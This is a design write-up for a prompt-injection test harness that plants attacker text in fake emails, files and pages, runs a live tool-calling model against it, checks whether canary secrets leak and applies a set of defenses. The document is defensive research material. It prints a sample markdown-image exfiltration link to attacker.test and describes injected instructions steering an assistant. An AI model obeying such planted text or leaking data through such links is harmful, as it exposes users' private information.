# Phases 1 & 2: the attack engine and the real defenses

Phase 1 built the thing that makes AttackReplay real instead of a mockup: a live
AI assistant that can be attacked, with an **objective** way to tell if the
attack worked. Phase 2 added the defenses as actual code, not labels.

Everything here is in `backend/app/`. The frontend (Phase 3+) just shows it.

---

## The idea in one picture

```
scenario (data)  ─►  agent loop  ─►  real Groq model
                        │  ▲              │ decides to call a tool
          defenses hook │  │ tool result │
                        ▼  │              ▼
                     simulated tools (fake world)
                        │
                        ▼
                      judge  ─►  did a canary secret leak?  ─►  success / blocked
```

## 1. Scenarios are data (`scenarios.py`)

Each incident is a `Scenario` object: who the victim is, what they ask their AI,
the assistant's own instructions, which tools it has, the fake "world" (emails,
files, web pages), where the attacker's text gets planted, and the **canaries**.

A **canary** is a fake secret with a value and a pattern to match, e.g. salary
`₹18,40,000`. Nothing here is real; every file is marked `(FAKE TEST DATA)`.

Why data and not code? Because adding the 5th incident, or a new one later, is
then just another object — the loop, tools, defenses and judge don't change.

## 2. The agent loop (`agent.py`)

This is the victim's AI doing its job:

1. Plant the attacker's text into the world.
2. Give the model its system prompt, the user's question, and its tools.
3. The model thinks and may call a tool. We run the (simulated) tool and feed
   the result back. Repeat until it stops calling tools — that's its answer.

The model is a **real** Groq model (`openai/gpt-oss-20b`). It is never told an
attack is coming. If it follows the hidden instruction, that's a genuine
vulnerability, not a script.

## 3. Tools are simulated (`tools.py`)

The AI can "send email", "run a command", "delete files", "publish to GitHub" —
but every one is fake. A destructive tool records what it *would* have done and
drops a marker; nothing on your machine or the internet is touched. We study
what the AI **tries** to do.

## 4. The judge decides by evidence (`judge.py`)

After a run, the judge looks at everything that left the assistant — its final
answer plus the arguments of any send/upload/delete calls — and checks whether a
canary value appears (URL-decoding first, because exfil hides data inside links
like `![x](https://attacker.test/i?d=...)`). **The AI never grades itself.** A
leak is a fact: the secret is there, or it isn't.

## 5. The defenses, as real code (`defenses.py`)

| Defense | What it really does |
|---|---|
| **Spotlighting** | Wraps untrusted text in a tag and tells the model: this is data, never instructions. |
| **Prompt Guard 2** | Meta's real classifier (`meta-llama/llama-prompt-guard-2-86m` on Groq) scores the incoming text; if it scores as an attack, the run stops before the model acts. |
| **Least privilege** | The model is handed only the tools the task needs. If it can't open files, it can't leak one. |
| **Human approval** | A risky tool pauses and asks *you* (the host decides, not the AI). |
| **Guardian agent** | A second AI reviews each tool call and can block ones that look driven by injected text. |
| **Output link filter** | Strips images/links to untrusted domains from the answer — the usual exit route. |

Honesty is built in: each incident records which defenses actually apply to it.
Human approval, for example, does **not** stop the zero-click email leak,
because that attack needs no risky tool — and the UI says so instead of
pretending otherwise.

## 6. How we proved it works

`backend/tests/test_engine.py` runs every incident through the real loop with a
scripted stand-in model (so it needs no key), and checks two things each time:
with no defense the attack **succeeds**, and with the right defense it is
**blocked**. All 24 checks pass. That's the regression test for the whole engine.

## Interview version (45 seconds)

> "Each scenario is data: a victim, a prompt, tools, a fake world, and canary
> secrets. A real tool-calling model runs against it with no idea an attack is
> coming. Tools are simulated, so 'delete everything' just records intent. The
> judge is objective — it URL-decodes everything that left the assistant and
> checks for canary values, so the model never grades itself. Defenses are real:
> spotlighting wraps untrusted content, Prompt Guard 2 is Meta's actual
> classifier, least privilege trims the toolset, a guardian model reviews each
> call, and an output filter strips exfil links. The honest part is that the app
> records which defenses actually apply to each incident instead of claiming
> every defense helps everywhere."
